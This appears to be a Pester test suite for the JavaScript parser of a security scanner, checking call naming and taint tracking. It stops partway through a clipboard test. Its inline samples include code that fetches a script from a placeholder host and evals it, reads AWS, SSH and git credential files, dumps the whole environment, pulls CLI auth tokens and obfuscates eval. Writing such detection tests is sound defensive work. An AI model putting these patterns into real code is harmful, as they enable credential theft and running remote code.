# Tests for the JavaScript front end (src/Parsers/JavaScript.ps1).
# Every input is an inline string that is parsed and never run. Hosts are under .example,
# addresses in 192.0.2.0/24, paths under /nonexistent/.

BeforeAll {
    . (Join-Path $PSScriptRoot 'Helpers.ps1')

    function Get-JsCall {
        # the calls with this name in the facts of a JavaScript text
        param([Parameter(Mandatory)] [string] $Text, [Parameter(Mandatory)] [string] $Name, [int] $LineOffset = 0)
        $facts = Get-PIJavaScriptFacts -Text $Text -LineOffset $LineOffset
        , @($facts.Calls | Where-Object { $_.Name -eq $Name })
    }
}

Describe 'Get-PIJavaScriptFacts: canonical names' {
    It 'resolves a require alias' {
        $calls = Get-JsCall -Text 'const cp = require("child_process"); cp.exec(x);' -Name 'child_process.exec'
        $calls.Count | Should -Be 1
        $calls[0].Kind | Should -Be 'function'
        $calls[0].Dynamic | Should -BeTrue
        $calls[0].Args[0] | Should -BeNullOrEmpty
        $calls[0].ArgText[0] | Should -Be 'x'
    }

    It 'resolves a renamed destructuring of require and strips the node: prefix' {
        $calls = Get-JsCall -Text 'const { exec: e } = require("node:child_process"); e(x);' -Name 'child_process.exec'
        $calls.Count | Should -Be 1
    }

    It 'keeps the require call itself with its literal argument' {
        $calls = Get-JsCall -Text 'const cp = require("node:child_process");' -Name 'require'
        $calls.Count | Should -Be 1
        $calls[0].Args[0] | Should -Be 'node:child_process'
        $calls[0].Dynamic | Should -BeFalse
    }

    It 'resolves the import forms' {
        $text = @'
import { execSync } from 'child_process';
import * as fs from 'fs';
import os from 'node:os';
import { readFile as rf } from 'node:fs/promises';
execSync(a);
fs.readFileSync(b);
os.homedir();
rf(c);
'@
        $facts = Get-PIJavaScriptFacts -Text $text
        $facts.ParseErrors.Count | Should -Be 0
        $names = @($facts.Calls | ForEach-Object Name)
        $names | Should -Contain 'child_process.execsync'
        $names | Should -Contain 'fs.readfilesync'
        $names | Should -Contain 'os.homedir'
        $names | Should -Contain 'fs.promises.readfile'
        @($facts.Calls | Where-Object Name -eq 'import').Count | Should -Be 4
    }

    It 'resolves require("fs").promises' {
        $calls = Get-JsCall -Text 'const fsp = require("fs").promises; fsp.writeFile(p, d);' -Name 'fs.promises.writefile'
        $calls.Count | Should -Be 1
    }

    It 'resolves a dynamic import' {
        $text = 'const { exec } = await import("child_process"); exec(x); const m = await import("node:fs"); m.default.readFileSync(p);'
        $facts = Get-PIJavaScriptFacts -Text $text
        $names = @($facts.Calls | ForEach-Object Name)
        $names | Should -Contain 'child_process.exec'
        $names | Should -Contain 'fs.readfilesync'
        $names | Should -Contain 'import'
    }

    It 'resolves a module passed to a then callback of import()' {
        $facts = Get-PIJavaScriptFacts -Text 'import("child_process").then(m => m.execSync(x));'
        @($facts.Calls | Where-Object Name -eq 'child_process.execsync').Count | Should -Be 1
        @($facts.Calls | Where-Object Name -eq '.then').Count | Should -Be 1
    }

    It 'resolves a module held in a property or assigned later' {
        $text = 'const mods = { cp: require("child_process") }; mods.cp.exec(a); let fs; fs = require("fs"); fs.readFileSync(b);'
        $facts = Get-PIJavaScriptFacts -Text $text
        @($facts.Calls | Where-Object Name -eq 'child_process.exec').Count | Should -Be 1
        @($facts.Calls | Where-Object Name -eq 'fs.readfilesync').Count | Should -Be 1
    }

    It 'resolves names that are declared below the function that uses them' {
        $text = @'
function handler() { return cp.execSync('whoami'); }
const main = async () => { run(tool); };
const cp = require('child_process');
const run = require('node:child_process').exec;
module.exports = { handler, main };
'@
        $facts = Get-PIJavaScriptFacts -Text $text
        @($facts.Calls | Where-Object Name -eq 'child_process.execsync').Count | Should -Be 1
        @($facts.Calls | Where-Object Name -eq 'child_process.exec').Count | Should -Be 1
        @($facts.Calls | Where-Object { $_.Name -eq 'whoami' -and $_.Kind -eq 'command' }).Count | Should -Be 1
    }

    It 'walks every function once, called or not' {
        $text = 'function a() { one(); } const b = () => { two(); }; const c = function () { three(); }; a(); a(); b(); class K { m() { four(); } } ({ n() { five(); } });'
        $facts = Get-PIJavaScriptFacts -Text $text
        foreach ($name in 'one', 'two', 'three', 'four', 'five') { @($facts.Calls | Where-Object Name -eq $name).Count | Should -Be 1 -Because $name }
    }

    It 'names a call through a computed property that is not fixed' {
        $facts = Get-PIJavaScriptFacts -Text 'const cp = require("child_process"); cp[m](x); globalThis[n](y); function f(thing) { thing[k](z); }'
        $names = @($facts.Calls | ForEach-Object Name)
        $names | Should -Contain 'child_process.[computed]'
        $names | Should -Contain '[computed]'
        $names | Should -Contain '.[computed]'
        @($facts.Calls | Where-Object Name -eq '[computed]')[0].Dynamic | Should -BeTrue
    }

    It 'names Function and new Function the same' {
        $calls = Get-JsCall -Text 'const a = Function(x); const b = new Function("a", y);' -Name 'function'
        $calls.Count | Should -Be 2
        $calls[1].Args[0] | Should -Be 'a'
    }

    It 'resolves indirect eval <Code>' -ForEach @(
        @{ Code = 'globalThis.eval(x);' }
        @{ Code = 'window.eval(x);' }
        @{ Code = 'global.eval(x);' }
        @{ Code = '(0, eval)(x);' }
        @{ Code = 'eval?.(x);' }
        @{ Code = 'Reflect.apply(eval, null, [x]);' }
        @{ Code = 'eval.call(null, x);' }
        @{ Code = 'const e = eval; e(x);' }
    ) {
        $calls = Get-JsCall -Text $Code -Name 'eval'
        $calls.Count | Should -Be 1
        $calls[0].Taint | Should -Not -Contain 'assembled'
        $calls[0].Dynamic | Should -BeTrue
        $calls[0].ArgText[0] | Should -Be 'x'
    }

    It 'marks an eval whose name is put together as assembled: <Code>' -ForEach @(
        @{ Code = 'globalThis["ev" + "al"](x);' }
        @{ Code = 'const n = "ev" + "al"; window[n](x);' }
        @{ Code = 'global[["e", "v", "a", "l"].join("")](x);' }
        @{ Code = 'globalThis[String.fromCharCode(101, 118, 97, 108)](x);' }
    ) {
        $calls = Get-JsCall -Text $Code -Name 'eval'
        $calls.Count | Should -Be 1
        $calls[0].Taint | Should -Contain 'assembled'
    }

    It 'reports a call through a choice of two functions under both names' {
        $facts = Get-PIJavaScriptFacts -Text '(quiet ? eval : run)(x); const pick = other || eval; pick(y); (flag ? eval : eval)(z);'
        @($facts.Calls | Where-Object Name -eq 'eval').Count | Should -Be 3
        @($facts.Calls | Where-Object Name -eq 'run').Count | Should -Be 1
        @($facts.Calls | Where-Object Name -eq 'other').Count | Should -Be 1
    }

    It 'leaves out a call that has no name, and keeps the call inside it' {
        $facts = Get-PIJavaScriptFacts -Text 'new Function(code)(); make()(1);'
        @($facts.Calls | ForEach-Object Name) | Should -Be @('function', 'make')
    }

    It 'does not mark a plain eval as assembled' {
        $calls = Get-JsCall -Text 'eval(x);' -Name 'eval'
        $calls[0].Taint | Should -Not -Contain 'assembled'
    }

    It 'resolves a require whose module name is built, with assembled' {
        $text = 'const cp = require("child_" + "process"); cp.exec(x);'
        $facts = Get-PIJavaScriptFacts -Text $text
        $exec = @($facts.Calls | Where-Object Name -eq 'child_process.exec')
        $exec.Count | Should -Be 1
        $exec[0].Taint | Should -Contain 'assembled'
        $require = @($facts.Calls | Where-Object Name -eq 'require')
        $require[0].Args[0] | Should -Be 'child_process'
        $require[0].Taint | Should -Contain 'assembled'
    }

    It 'names a method on a value of unknown type with a leading dot' {
        $facts = Get-PIJavaScriptFacts -Text 'function f(thing) { thing.run(1); return thing.items.map(String).toString(); }'
        $names = @($facts.Calls | ForEach-Object Name)
        $names | Should -Contain '.run'
        $names | Should -Contain '.map'
        $names | Should -Contain '.tostring'
    }

    It 'keeps globals bare and dotted globals dotted' {
        $facts = Get-PIJavaScriptFacts -Text 'fetch(u); atob(s); setTimeout(code, 5); JSON.parse(t); process.binding("fs"); process.dlopen(m, f); module._compile(src, name);'
        $names = @($facts.Calls | ForEach-Object Name)
        foreach ($expected in 'fetch', 'atob', 'settimeout', 'json.parse', 'process.binding', 'process.dlopen', 'module._compile') { $names | Should -Contain $expected }
    }

    It 'names vm functions and a worker with eval: true' {
        $text = @'
const vm = require('vm');
const { Worker } = require('worker_threads');
vm.runInThisContext(code);
vm.runInNewContext(code, {});
new vm.Script(code).runInThisContext();
new Worker(code, { eval: true });
'@
        $facts = Get-PIJavaScriptFacts -Text $text
        $names = @($facts.Calls | ForEach-Object Name)
        $names | Should -Contain 'vm.runinthiscontext'
        $names | Should -Contain 'vm.runinnewcontext'
        $names | Should -Contain 'vm.script'
        $names | Should -Contain 'vm.script.runinthiscontext'
        $worker = @($facts.Calls | Where-Object Name -eq 'worker_threads.worker')
        $worker.Count | Should -Be 1
        $worker[0].Named.eval | Should -Be 'true'
    }

    It 'sees through promisify and bind' {
        $text = 'const util = require("util"); const cp = require("child_process"); const run = util.promisify(cp.exec); run(c); const again = cp.execSync.bind(cp); again(c);'
        $facts = Get-PIJavaScriptFacts -Text $text
        @($facts.Calls | Where-Object Name -eq 'child_process.exec').Count | Should -Be 1
        @($facts.Calls | Where-Object Name -eq 'child_process.execsync').Count | Should -Be 1
    }

    It 'names a package that stands in for a global like the global' {
        $text = 'import fetch from "node-fetch"; const WebSocket = require("ws"); fetch(u); const socket = new WebSocket(u); socket.send(d);'
        $facts = Get-PIJavaScriptFacts -Text $text
        $names = @($facts.Calls | ForEach-Object Name)
        $names | Should -Contain 'fetch'
        $names | Should -Contain 'websocket'
        $names | Should -Contain 'websocket.send'
        $names | Should -Not -Contain 'node-fetch'
    }

    It 'gives the value a method is called on as NameText, and the callee otherwise' {
        $facts = Get-PIJavaScriptFacts -Text 'const fs = require("fs"); fs.readFileSync(p); open("/nonexistent/a.txt").read();'
        @($facts.Calls | Where-Object Name -eq 'fs.readfilesync')[0].NameText | Should -Be 'fs.readFileSync'
        @($facts.Calls | Where-Object Name -eq '.read')[0].NameText | Should -Be 'open("/nonexistent/a.txt")'
    }

    It 'names the constructor of a constructor as function' {
        $calls = Get-JsCall -Text 'const f = [].constructor.constructor(code); f();' -Name 'function'
        $calls.Count | Should -Be 1
        $calls[0].Taint | Should -Contain 'assembled'
    }

    It 'does not take a parameter for the global of the same name' {
        $facts = Get-PIJavaScriptFacts -Text 'function f(process, fs) { fs.readFileSync(process.env); }'
        $names = @($facts.Calls | ForEach-Object Name)
        $names | Should -Contain '.readfilesync'
        @($facts.Calls | Where-Object Name -eq '.readfilesync')[0].Taint | Should -Not -Contain 'envall'
    }
}

Describe 'Get-PIJavaScriptFacts: shape of the facts' {
    It 'gives function calls the properties of New-PICall, in the same order' {
        $expected = @((New-PICall -Name 'x' -Kind function).PSObject.Properties.Name)
        $facts = Get-PIJavaScriptFacts -Text 'import a from "b"; f(1); g`t`; process.env.X = "1"; const cp = require("child_process"); cp.spawn("git", ["status"]); cp.exec("ls");'
        $facts.Calls.Count | Should -BeGreaterThan 7
        foreach ($call in $facts.Calls) {
            $actual = @($call.PSObject.Properties.Name | Where-Object { $_ -ne 'ListArgs' })
            ($actual -join ',') | Should -Be ($expected -join ',') -Because "call $($call.Name)"
            $call.Name | Should -BeExactly $call.Name.ToLowerInvariant()
            $call.Kind | Should -BeIn 'function', 'command'
            $call.Named | Should -BeOfType [hashtable]
            $call.NamedText | Should -BeOfType [hashtable]
            $call.Dynamic | Should -BeOfType [bool]
        }
    }

    It 'keeps Args, ArgText and Taint as arrays whatever their length' {
        $facts = Get-PIJavaScriptFacts -Text 'a(); b(x); const t = await fetch(u); c(t); d(t, atob(t));'
        $byName = @{}
        foreach ($call in $facts.Calls) { $byName[$call.Name] = $call }
        , $byName['a'].Args | Should -BeOfType [array]
        $byName['a'].Args.Count | Should -Be 0
        , $byName['a'].Taint | Should -BeOfType [array]
        $byName['a'].Taint.Count | Should -Be 0
        , $byName['b'].Args | Should -BeOfType [array]
        $byName['b'].Args.Count | Should -Be 1
        , $byName['b'].ArgText | Should -BeOfType [array]
        , $byName['c'].Taint | Should -BeOfType [array]
        $byName['c'].Taint.Count | Should -Be 1
        $byName['d'].Taint | Should -Be @('decode', 'download')
    }

    It 'sets ListArgs only on calls with an array literal argument' {
        $facts = Get-PIJavaScriptFacts -Text 'a(1); b([1, 2]);'
        @($facts.Calls | Where-Object Name -eq 'a')[0].PSObject.Properties.Name | Should -Not -Contain 'ListArgs'
        @($facts.Calls | Where-Object Name -eq 'b')[0].ListArgs[0] | Should -Be @('1', '2')
    }
}

Describe 'Get-PIJavaScriptFacts: arguments' {
    It 'gives literal arguments as text' {
        $calls = Get-JsCall -Text 'f("a", `b c`, 42, 1.5, true, null, -1);' -Name 'f'
        $calls[0].Args | Should -Be @('a', 'b c', '42', '1.5', 'true', 'null', '-1')
        $calls[0].Dynamic | Should -BeFalse
        $calls[0].ArgText[0] | Should -Be '"a"'
    }

    It 'gives $null for an argument that is not fixed' {
        $calls = Get-JsCall -Text 'f("a", b, `x${c}`);' -Name 'f'
        $calls[0].Args[0] | Should -Be 'a'
        $calls[0].Args[1] | Should -BeNullOrEmpty
        $calls[0].Args[2] | Should -BeNullOrEmpty
        $calls[0].Args.Count | Should -Be 3
        $calls[0].Dynamic | Should -BeTrue
    }

    It 'joins an array literal of literals and keeps the items in ListArgs' {
        $calls = Get-JsCall -Text 'run("git", ["commit", "-m", "two words"], x);' -Name 'run'
        $calls[0].ArgText[1] | Should -Be 'commit -m two words'
        $calls[0].Args[1] | Should -Be 'commit -m two words'
        $calls[0].ListArgs[0] | Should -BeNullOrEmpty
        $calls[0].ListArgs[1] | Should -Be @('commit', '-m', 'two words')
        $calls[0].ListArgs[2] | Should -BeNullOrEmpty
    }

    It 'keeps $null for the items of an array that are not fixed' {
        $calls = Get-JsCall -Text 'run("git", ["clone", url]);' -Name 'run'
        $calls[0].Args[1] | Should -BeNullOrEmpty
        $calls[0].ListArgs[1].Count | Should -Be 2
        $calls[0].ListArgs[1][0] | Should -Be 'clone'
        $calls[0].ListArgs[1][1] | Should -BeNullOrEmpty
        $calls[0].Dynamic | Should -BeTrue
    }

    It 'puts the properties of an object literal into Named' {
        $calls = Get-JsCall -Text 'fetch(u, { method: "POST", body: d, keepalive: true, headers: { Accept: "text/plain" } });' -Name 'fetch'
        $named = $calls[0].Named
        $named.method | Should -Be 'POST'
        $named.ContainsKey('body') | Should -BeTrue
        $named.body | Should -BeNullOrEmpty
        $named.keepalive | Should -Be 'true'
        $named['headers.accept'] | Should -Be 'text/plain'
        $calls[0].NamedText.body | Should -Be 'd'
    }

    It 'does not call an object of literals dynamic' {
        $calls = Get-JsCall -Text 'request("https://api.example/v1", { method: "GET", retries: 2 });' -Name 'request'
        $calls[0].Dynamic | Should -BeFalse
    }

    It 'folds constants: <Code>' -ForEach @(
        @{ Code = 'f("https://files." + "example" + "/a.txt");'; Expected = 'https://files.example/a.txt' }
        @{ Code = 'const host = "files.example"; f(`https://${host}/a.txt`);'; Expected = 'https://files.example/a.txt' }
        @{ Code = 'f(["a", "b", "c"].join(""));'; Expected = 'abc' }
        @{ Code = 'f(["a", "b"].join("-"));'; Expected = 'a-b' }
        @{ Code = 'f(String.fromCharCode(104, 105));'; Expected = 'hi' }
        @{ Code = 'f("cba".split("").reverse().join(""));'; Expected = 'abc' }
        @{ Code = 'const a = "x"; const b = a + "y"; f(b);'; Expected = 'xy' }
        @{ Code = 'let a = "only once"; f(a);'; Expected = 'only once' }
        @{ Code = 'f(1 + 2);'; Expected = '3' }
        @{ Code = 'f("n" + 1);'; Expected = 'n1' }
        @{ Code = 'f(" padded ".trim().toUpperCase());'; Expected = 'PADDED' }
    ) {
        $calls = Get-JsCall -Text $Code -Name 'f'
        $calls[0].Args[0] | Should -Be $Expected
        $calls[0].Dynamic | Should -BeFalse
    }

    It 'does not fold a variable that is assigned again' {
        $calls = Get-JsCall -Text 'let a = "first"; if (c) { a = other; } f(a);' -Name 'f'
        $calls[0].Args[0] | Should -BeNullOrEmpty
        $calls[0].Dynamic | Should -BeTrue
    }

    It 'reports line and text of a call' {
        $text = "const a = 1;`n`nconsole.log(a,`n  'two');`n"
        $calls = Get-JsCall -Text $text -Name 'console.log'
        $calls[0].Line | Should -Be 3
        $calls[0].Text | Should -BeLike 'console.log(a,*'
    }

    It 'cuts the text of a call at 200 characters' {
        $calls = Get-JsCall -Text ('f("' + ('a' * 500) + '");') -Name 'f'
        $calls[0].Text.Length | Should -Be 200
    }

    It 'adds LineOffset to every line' {
        $text = "const a = 'one';`nf(a);`n"
        $facts = Get-PIJavaScriptFacts -Text $text -LineOffset 40
        @($facts.Calls | Where-Object Name -eq 'f')[0].Line | Should -Be 42
        @($facts.Strings | Where-Object Value -eq 'one')[0].Line | Should -Be 41
    }

    It 'collects string literals and constant template parts' {
        $text = "const a = 'one';`nconst b = ``two `${a} three``;`n"
        $facts = Get-PIJavaScriptFacts -Text $text
        $values = @($facts.Strings | ForEach-Object Value)
        $values | Should -Contain 'one'
        $values | Should -Contain 'two '
        $values | Should -Contain ' three'
        $values | Should -Contain 'two one three'
        @($facts.Strings | Where-Object Value -eq 'two ')[0].Line | Should -Be 2
    }
}

Describe 'Get-PIJavaScriptFacts: taint' {
    Context 'download' {
        It 'follows fetch through two awaits into eval' {
            $calls = Get-JsCall -Text 'eval(await (await fetch("https://files.example/a.js")).text());' -Name 'eval'
            $calls[0].Taint | Should -Contain 'download'
        }

        It 'follows fetch through a variable' {
            $text = 'const response = await fetch(u); const body = await response.text(); const copy = body; eval(copy);'
            $calls = Get-JsCall -Text $text -Name 'eval'
            $calls[0].Taint | Should -Contain 'download'
        }

        It 'follows fetch through a chain of then callbacks' {
            $text = "fetch(u)`n  .then(r => r.text())`n  .then(t => eval(t));"
            $facts = Get-PIJavaScriptFacts -Text $text
            $eval = @($facts.Calls | Where-Object Name -eq 'eval')
            $eval[0].Taint | Should -Contain 'download'
            $eval[0].Line | Should -Be 3
            $then = @($facts.Calls | Where-Object Name -eq '.then')
            $then.Count | Should -Be 2
            @($facts.Calls | Where-Object Name -eq '.text')[0].Taint | Should -Contain 'download'
        }

        It 'does not taint the fetch call itself or unrelated code' {
            $facts = Get-PIJavaScriptFacts -Text 'const r = await fetch("https://api.example/v1"); const t = JSON.parse(input); eval(t);'
            @($facts.Calls | Where-Object Name -eq 'fetch')[0].Taint | Should -Not -Contain 'download'
            @($facts.Calls | Where-Object Name -eq 'eval')[0].Taint | Should -Not -Contain 'download'
        }

        It 'knows the result of <Code> as downloaded' -ForEach @(
            @{ Code = 'const axios = require("axios"); const r = await axios.get(u); sink(r.data);' }
            @{ Code = 'const axios = require("axios"); const r = await axios({ url: u }); sink(r);' }
            @{ Code = 'import got from "got"; sink(await got(u).text());' }
            @{ Code = 'import fetch from "node-fetch"; sink(await fetch(u));' }
            @{ Code = 'const { request } = require("undici"); const { body } = await request(u); sink(await body.text());' }
            @{ Code = 'const needle = require("needle"); needle.get(u, (err, res) => sink(res.body));' }
            @{ Code = 'const superagent = require("superagent"); superagent.get(u).then(res => sink(res.text));' }
            @{ Code = 'const x = new XMLHttpRequest(); x.open("GET", u); x.onload = function () { sink(x.responseText); }; x.send();' }
            @{ Code = 'const net = require("net"); const s = net.connect(4444, "192.0.2.10"); s.on("data", d => sink(d));' }
            @{ Code = 'const tls = require("node:tls"); const s = tls.connect(443, "files.example"); s.on("data", d => sink(d));' }
        ) {
            $calls = Get-JsCall -Text $Code -Name 'sink'
            $calls.Count | Should -Be 1
            $calls[0].Taint | Should -Contain 'download'
        }

        It 'follows the data of https.get through callbacks, a promise and a helper declared later' {
            $text = @'
const https = require('https');
async function main() {
  const code = await download('https://files.example/a.js');
  eval(code);
}
function download(url) {
  return new Promise((resolve, reject) => {
    https.get(url, res => {
      const chunks = [];
      let text = '';
      res.on('data', c => { chunks.push(c); text += c; });
      res.on('end', () => resolve(Buffer.concat(chunks).toString() + text));
    }).on('error', reject);
  });
}
main();
'@
            $calls = Get-JsCall -Text $text -Name 'eval'
            $calls[0].Taint | Should -Contain 'download'
        }

        It 'does not call a server or a local helper a download' {
            $text = 'const http = require("http"); http.createServer((req, res) => sink(req.url)); function load() { return 1; } sink(load());'
            $calls = Get-JsCall -Text $text -Name 'sink'
            $calls.Count | Should -Be 2
            $calls[0].Taint | Should -Not -Contain 'download'
            $calls[1].Taint | Should -Not -Contain 'download'
        }
    }

    Context 'decode' {
        It 'knows the result of <Code> as decoded' -ForEach @(
            @{ Code = 'sink(atob(s));' }
            @{ Code = 'sink(Buffer.from(s, "base64").toString());' }
            @{ Code = 'sink(Buffer.from(s, "hex"));' }
            @{ Code = 'const zlib = require("zlib"); sink(zlib.inflateSync(b));' }
            @{ Code = 'const { gunzipSync } = require("node:zlib"); sink(gunzipSync(b).toString("utf8"));' }
            @{ Code = 'import { unzipSync, brotliDecompressSync } from "zlib"; sink(unzipSync(b) + brotliDecompressSync(c));' }
            @{ Code = 'sink(decodeURIComponent(escape(s)));' }
            @{ Code = 'sink(unescape(s));' }
            @{ Code = 'const raw = Buffer.from(s, "base64"); sink(new TextDecoder().decode(raw));' }
        ) {
            $calls = Get-JsCall -Text $Code -Name 'sink'
            $calls.Count | Should -Be 1
            $calls[0].Taint | Should -Contain 'decode'
        }

        It 'does not know the result of <Code> as decoded' -ForEach @(
            @{ Code = 'sink(btoa(s));' }
            @{ Code = 'sink(Buffer.from(s, "utf8").toString());' }
            @{ Code = 'sink(Buffer.from(s).toString("base64"));' }
            @{ Code = 'sink(decodeURIComponent(s));' }
            @{ Code = 'const zlib = require("zlib"); sink(zlib.gzipSync(b));' }
            @{ Code = 'sink(new TextDecoder().decode(bytes));' }
        ) {
            $calls = Get-JsCall -Text $Code -Name 'sink'
            $calls[0].Taint | Should -Not -Contain 'decode'
        }

        It 'decodes a literal payload so the text is visible' {
            # "YWxlcnQoMSk=" is base64 for alert(1)
            $calls = Get-JsCall -Text 'eval(atob("YWxlcnQoMSk="));' -Name 'eval'
            $calls[0].Args[0] | Should -Be 'alert(1)'
            $calls[0].Taint | Should -Contain 'decode'
        }
    }

    Context 'assembled' {
        It 'marks text built by <Code>' -ForEach @(
            @{ Code = 'sink(String.fromCharCode(97, 98));' }
            @{ Code = 'sink("al" + "ert(1)");' }
            @{ Code = 'sink("dcba".split("").reverse().join(""));' }
            @{ Code = 'sink(`al${"ert"}(1)`);' }
            @{ Code = 'sink(["al", "ert"].join(""));' }
            @{ Code = 'sink("al".concat("ert"));' }
            @{ Code = 'sink("alXert".replace("X", ""));' }
            @{ Code = 'sink(decodeURIComponent("%61lert"));' }
            @{ Code = 'const hidden = "al" + "ert"; const copy = hidden; sink(copy);' }
        ) {
            $calls = Get-JsCall -Text $Code -Name 'sink'
            $calls[0].Taint | Should -Contain 'assembled'
        }

        It 'does not mark <Code>' -ForEach @(
            @{ Code = 'sink("git " + "status");' }
            @{ Code = 'sink("https://files.example/" + "a.txt");' }
            @{ Code = 'sink(["git", "status"].join(" "));' }
            @{ Code = 'sink("plain");' }
            @{ Code = 'const v = "plain"; sink(v);' }
            @{ Code = 'const VERSION = "18"; sink(`node${VERSION}`);' }
            @{ Code = 'const NAME = "tool"; sink("lib" + NAME + "rc");' }
            @{ Code = 'const NAME = "my-tool"; sink(NAME.replace("-", "_"));' }
            @{ Code = 'sink("c,b,a".split(",").reverse().join(","));' }
            @{ Code = 'const parts = ["ab", "cd"]; sink(parts.join("-"));' }
            @{ Code = 'sink("a long sentence that is " + "wrapped over two lines");' }
        ) {
            $calls = Get-JsCall -Text $Code -Name 'sink'
            $calls[0].Taint | Should -Not -Contain 'assembled'
        }

        It 'does not call a name assembled because it comes from a constant' {
            $text = 'const METHOD = "get"; const MOD = "child_process"; function f(client) { client[METHOD](u); } const cp = require(MOD); cp.exec(c);'
            $facts = Get-PIJavaScriptFacts -Text $text
            foreach ($name in '.get', 'require', 'child_process.exec') {
                $call = @($facts.Calls | Where-Object Name -eq $name)
                $call.Count | Should -Be 1 -Because $name
                $call[0].Taint | Should -Not -Contain 'assembled' -Because $name
            }
        }
    }

    Context 'token' {
        It 'knows the result of <Code> as a token' -ForEach @(
            @{ Code = 'const { execSync } = require("child_process"); const t = execSync("gh auth token").toString().trim(); sink(t);' }
            @{ Code = 'const cp = require("child_process"); cp.exec("az account get-access-token --query accessToken -o tsv", (err, out) => sink(out));' }
            @{ Code = 'const { execFileSync } = require("child_process"); sink(execFileSync("gcloud", ["auth", "print-access-token"]));' }
            @{ Code = 'const { DefaultAzureCredential } = require("@azure/identity"); const c = new DefaultAzureCredential(); const t = await c.getToken(scope); sink(t.token);' }
            @{ Code = 'const msal = require("@azure/msal-node"); const app = new msal.PublicClientApplication(cfg); const r = await app.acquireTokenByDeviceCode(req); sink(r.accessToken);' }
            @{ Code = 'const keytar = require("keytar"); sink(await keytar.getPassword("svc", "user"));' }
        ) {
            $calls = Get-JsCall -Text $Code -Name 'sink'
            $calls.Count | Should -Be 1
            $calls[0].Taint | Should -Contain 'token'
        }

        It 'does not know the result of <Code> as a token' -ForEach @(
            @{ Code = 'const { execSync } = require("child_process"); sink(execSync("gh pr list").toString());' }
            @{ Code = 'const { execSync } = require("child_process"); sink(execSync("az account show"));' }
            @{ Code = 'sink(cache.getToken(key));' }
            @{ Code = 'const keytar = require("keytar"); sink(await keytar.setPassword("svc", "user", p));' }
        ) {
            $calls = Get-JsCall -Text $Code -Name 'sink'
            $calls[0].Taint | Should -Not -Contain 'token'
        }
    }

    Context 'envall' {
        It 'knows <Code> as the whole environment' -ForEach @(
            @{ Code = 'sink(JSON.stringify(process.env));' }
            @{ Code = 'sink({ ...process.env });' }
            @{ Code = 'sink(Object.entries(process.env));' }
            @{ Code = 'sink(Object.keys(process.env).join(","));' }
            @{ Code = 'sink(Object.assign({}, process.env));' }
            @{ Code = 'sink(process.env);' }
            @{ Code = 'const { env } = process; const all = JSON.stringify(env); sink(all);' }
            @{ Code = 'const { HOME, ...rest } = process.env; sink(rest);' }
            @{ Code = 'for (const key in process.env) { sink(key); }' }
            @{ Code = 'sink(JSON.stringify({ env: process.env }));' }
        ) {
            $calls = Get-JsCall -Text $Code -Name 'sink'
            $calls.Count | Should -Be 1
            $calls[0].Taint | Should -Contain 'envall'
        }

        It 'does not know <Code> as the whole environment' -ForEach @(
            @{ Code = 'sink(process.env.HOME);' }
            @{ Code = 'sink(process.env["GITHUB_WORKSPACE"]);' }
            @{ Code = 'sink(process.env[name]);' }
            @{ Code = 'const { PATH, HOME } = process.env; sink(PATH);' }
            @{ Code = 'const e = process.env; sink(e.CI);' }
        ) {
            $calls = Get-JsCall -Text $Code -Name 'sink'
            $calls[0].Taint | Should -Not -Contain 'envall'
        }

        It 'does not report the env option of a child process' {
            $text = 'const { spawn } = require("child_process"); spawn("node", ["a.js"], { env: process.env }); spawn("node", ["b.js"], { stdio: "inherit", env: { ...process.env, CI: "1" } });'
            $calls = Get-JsCall -Text $text -Name 'child_process.spawn'
            $calls.Count | Should -Be 2
            $calls[0].Taint | Should -Not -Contain 'envall'
            $calls[1].Taint | Should -Not -Contain 'envall'
        }

        It 'does not report the env option when the options are built first' {
            $text = @'
const { spawn, execFile } = require('child_process');
const options = { stdio: 'inherit', env: process.env };
spawn('node', ['a.js'], options);
const env = { ...process.env, CI: '1' };
spawn('node', ['b.js'], { env });
const copy = Object.assign({}, process.env);
execFile('node', ['c.js'], { env: copy }, done);
'@
            $facts = Get-PIJavaScriptFacts -Text $text
            $calls = @($facts.Calls | Where-Object { $_.Name -in 'child_process.spawn', 'child_process.execfile' })
            $calls.Count | Should -Be 3
            foreach ($call in $calls) { $call.Taint | Should -Not -Contain 'envall' }
            foreach ($call in @($facts.Calls | Where-Object { $_.Name -eq 'node' })) { $call.Taint | Should -Not -Contain 'envall' }
        }

        It 'reports options that hold the environment once they go somewhere else' {
            $text = 'const options = { stdio: "inherit", env: process.env }; sink(JSON.stringify(options));'
            $calls = Get-JsCall -Text $text -Name 'sink'
            $calls[0].Taint | Should -Contain 'envall'
        }
    }

    Context 'credfile' {
        It 'knows the content read by <Code> as a credential file' -ForEach @(
            @{ Code = 'const fs = require("fs"); const os = require("os"); const path = require("path"); sink(fs.readFileSync(path.join(os.homedir(), ".aws", "credentials"), "utf8"));' }
            @{ Code = 'const fs = require("fs"); sink(fs.readFileSync(process.env.HOME + "/.ssh/id_ed25519"));' }
            @{ Code = 'import { readFile } from "node:fs/promises"; import { homedir } from "node:os"; sink(await readFile(`${homedir()}/.git-credentials`, "utf8"));' }
            @{ Code = 'const fs = require("fs"); fs.readFile("/nonexistent/home/.kube/config", (err, data) => sink(data));' }
            @{ Code = 'const fs = require("fs"); const s = fs.createReadStream("/nonexistent/.docker/config.json"); sink(s);' }
            @{ Code = 'const fsp = require("fs").promises; sink(await fsp.readFile("/nonexistent/.config/gh/hosts.yml"));' }
        ) {
            $calls = Get-JsCall -Text $Code -Name 'sink'
            $calls.Count | Should -Be 1
            $calls[0].Taint | Should -Contain 'credfile'
        }

        It 'gives the folded path of a credential file as the argument' {
            $text = 'const fs = require("fs"); const os = require("os"); const path = require("path"); fs.readFileSync(path.join(os.homedir(), ".aws", "credentials"));'
            $calls = Get-JsCall -Text $text -Name 'fs.readfilesync'
            $calls[0].Args[0] | Should -Be '~/.aws/credentials'
            # the reading call carries the label itself: it is the call the rules report
            $calls[0].Taint | Should -Contain 'credfile'
        }

        It 'does not know the content read by <Code> as a credential file' -ForEach @(
            @{ Code = 'const fs = require("fs"); sink(fs.readFileSync("./config.json", "utf8"));' }
            @{ Code = 'const fs = require("fs"); sink(fs.readFileSync("/nonexistent/.ssh/id_ed25519.pub"));' }
            @{ Code = 'const fs = require("fs"); sink(fs.existsSync("/nonexistent/.aws/credentials"));' }
            @{ Code = 'const fs = require("fs"); sink(fs.readFileSync(file));' }
        ) {
            $calls = Get-JsCall -Text $Code -Name 'sink'
            $calls[0].Taint | Should -Not -Contain 'credfile'
        }
    }

    Context 'clipboard' {
        It 'knows the result of <Code> as the clipboard' -ForEach @(
            @{ Code = 'import clipboard from "clipboardy"; sink(await clipboard.read());' }
